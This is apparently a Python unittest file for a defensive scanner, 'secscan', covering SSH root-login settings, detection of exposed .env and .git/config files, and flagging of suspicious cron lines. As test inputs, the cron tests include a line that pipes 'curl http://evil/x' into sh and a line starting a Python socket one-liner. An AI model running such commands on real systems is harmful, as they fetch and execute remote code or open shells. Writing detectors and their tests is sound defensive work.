"""Tests for the secscan 0.2.1 false-positive fixes."""
import os
import sys
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from secscan import checks, checks_extra  # noqa: E402
from secscan.core import FAIL, PASS, Context  # noqa: E402


class TestRootLogin(unittest.TestCase):
    def test_without_password_passes(self):
        self.assertEqual(checks.root_login_finding("without-password", "no").status, PASS)

    def test_prohibit_password_passes(self):
        self.assertEqual(checks.root_login_finding("prohibit-password", "yes").status, PASS)

    def test_no_passes(self):
        self.assertEqual(checks.root_login_finding("no", "yes").status, PASS)

    def test_explicit_yes_fails(self):
        self.assertEqual(checks.root_login_finding("yes", "yes").status, FAIL)

    def test_unset_with_password_auth_fails(self):
        self.assertEqual(checks.root_login_finding("", "yes").status, FAIL)

    def test_unset_without_password_auth_passes(self):
        self.assertEqual(checks.root_login_finding("", "no").status, PASS)


class TestWebLeak(unittest.TestCase):
    HTML_LATE = "x" * 300 + "<html><body>spa</body></html>"

    def test_html_content_type_not_flagged(self):
        self.assertFalse(checks.is_real_file_leak("/.env", 200, {"Content-Type": "text/html"}, self.HTML_LATE, 404, ""))

    def test_html_without_content_type_not_flagged(self):
        # <html appears after the first 200 chars and there is no Content-Type
        self.assertFalse(checks.is_real_file_leak("/.env", 200, {}, self.HTML_LATE, 404, ""))

    def test_spa_fallback_not_flagged(self):
        body = "spa index body"
        self.assertFalse(checks.is_real_file_leak("/.env", 200, {}, body, 200, "z" * len(body)))

    def test_real_env_flagged(self):
        body = "APP_KEY=abc123\nDB_PASSWORD=secret\n"
        self.assertTrue(checks.is_real_file_leak("/.env", 200, {"Content-Type": "text/plain"}, body, 404, ""))

    def test_env_without_assignments_not_flagged(self):
        self.assertFalse(checks.is_real_file_leak("/.env", 200, {"Content-Type": "text/plain"}, "just some text\n", 404, ""))

    def test_real_git_config_flagged(self):
        body = "[core]\n\trepositoryformatversion = 0\n"
        self.assertTrue(checks.is_real_file_leak("/.git/config", 200, {"Content-Type": "text/plain"}, body, 404, ""))

    def test_git_config_without_core_not_flagged(self):
        self.assertFalse(checks.is_real_file_leak("/.git/config", 200, {}, "Not found\n", 404, ""))


class TestSuspicious(unittest.TestCase):
    CERTBOT = "0 */12 * * * root test -x /usr/bin/certbot -a \\! -d /run/systemd/system && perl -e 'sleep int(rand(43200))' && certbot -q renew"

    def test_certbot_cron_not_flagged(self):
        self.assertIsNone(checks_extra.suspicious_line(self.CERTBOT))

    def test_certbot_renew_short_not_flagged(self):
        self.assertIsNone(checks_extra.suspicious_line("15 3 * * * root /usr/bin/certbot -q renew"))

    def test_curl_pipe_shell_flagged(self):
        self.assertIsNotNone(checks_extra.suspicious_line("* * * * * curl http://evil/x | sh"))

    def test_python_socket_flagged(self):
        self.assertIsNotNone(checks_extra.suspicious_line("*/5 * * * * python3 -c 'import socket,os'"))

    def test_bare_perl_sleep_not_flagged(self):
        self.assertIsNone(checks_extra.suspicious_line("0 3 * * * root perl -e 'sleep int(rand(43200))'"))


class TestHeuristics(unittest.TestCase):
    def test_kernel_heuristic_is_info(self):
        f = checks.kernel_heuristic_finding("4.15.0-1-generic")
        self.assertIsNotNone(f)
        self.assertEqual(f.status, "INFO")
        self.assertTrue(f.title.startswith("Heuristic:"))

    def test_modern_kernel_no_finding(self):
        self.assertIsNone(checks.kernel_heuristic_finding("6.1.0-generic"))

    def test_origin_heuristic_is_info(self):
        ctx = Context(hostname="h.example")
        with mock.patch.object(checks.socket, "gethostbyname", return_value="1.2.3.4"):
            out = checks._origin_exposure(ctx, "1.2.3.4")
        self.assertTrue(any(f.status == "INFO" and f.title.startswith("Heuristic:") for f in out))


if __name__ == "__main__":
    unittest.main()
